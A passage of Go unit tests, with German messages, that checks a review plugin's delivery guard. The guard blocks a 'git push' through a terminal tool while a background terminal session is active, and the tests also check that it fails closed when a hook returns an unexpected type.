		if mgr.RunningCount() == 0 {
			t.Fatal("erwartete mindestens eine aktive Background-Session")
		}

		resWhileBG := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
		if resWhileBG.OK == nil || *resWhileBG.OK || termCalls.Load() != 0 {
			t.Fatalf("git push während aktiver Background-Session hätte blockiert werden müssen: %+v", resWhileBG)
		}
		if !strings.Contains(resWhileBG.Text, "Terminal-Session") {
			t.Fatalf("Fehlermeldung %q nennt keine aktive Terminal-Session", resWhileBG.Text)
		}

		mgr.Kill(1)
		resAfterKill := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
		if resAfterKill.OK == nil || !*resAfterKill.OK || termCalls.Load() != 1 {
			t.Fatalf("git push nach Beenden der Background-Session hätte bestehen müssen: %+v", resAfterKill)
		}

		// Direkte TerminalBusyFunc-Anbindung (wie in cmd/s0lite/main.go) ebenfalls prüfen.
		h.reviewExt.TerminalBusyFunc = func() bool { return true }
		resBusyFunc := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
		if resBusyFunc.OK == nil || *resBusyFunc.OK || termCalls.Load() != 1 {
			t.Fatalf("TerminalBusyFunc=true hätte git push blockieren müssen: %+v", resBusyFunc)
		}
		h.reviewExt.TerminalBusyFunc = func() bool { return false }
		resIdleFunc := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
		if resIdleFunc.OK == nil || !*resIdleFunc.OK || termCalls.Load() != 2 {
			t.Fatalf("TerminalBusyFunc=false hätte git push erlauben müssen: %+v", resIdleFunc)
		}
	})
}

func TestDeliveryGuardRejectsUnexpectedTerminalRunningType(t *testing.T) {
	h := newReviewPluginHarness(t, map[string]any{"mode": "enforce"}, nil)
	h.hooks.After("terminal.running", 0, func(c *core.Call) error {
		c.Result = "unexpected-string"
		return nil
	})
	msg := h.reviewExt.checkRunningTerminalSessions(context.Background(), "git push")
	if !strings.Contains(msg, "unerwarteter Rückgabetyp") {
		t.Fatalf("erwartete fail-closed Meldung für unerwarteten Rückgabetyp, bekam %q", msg)
	}
}
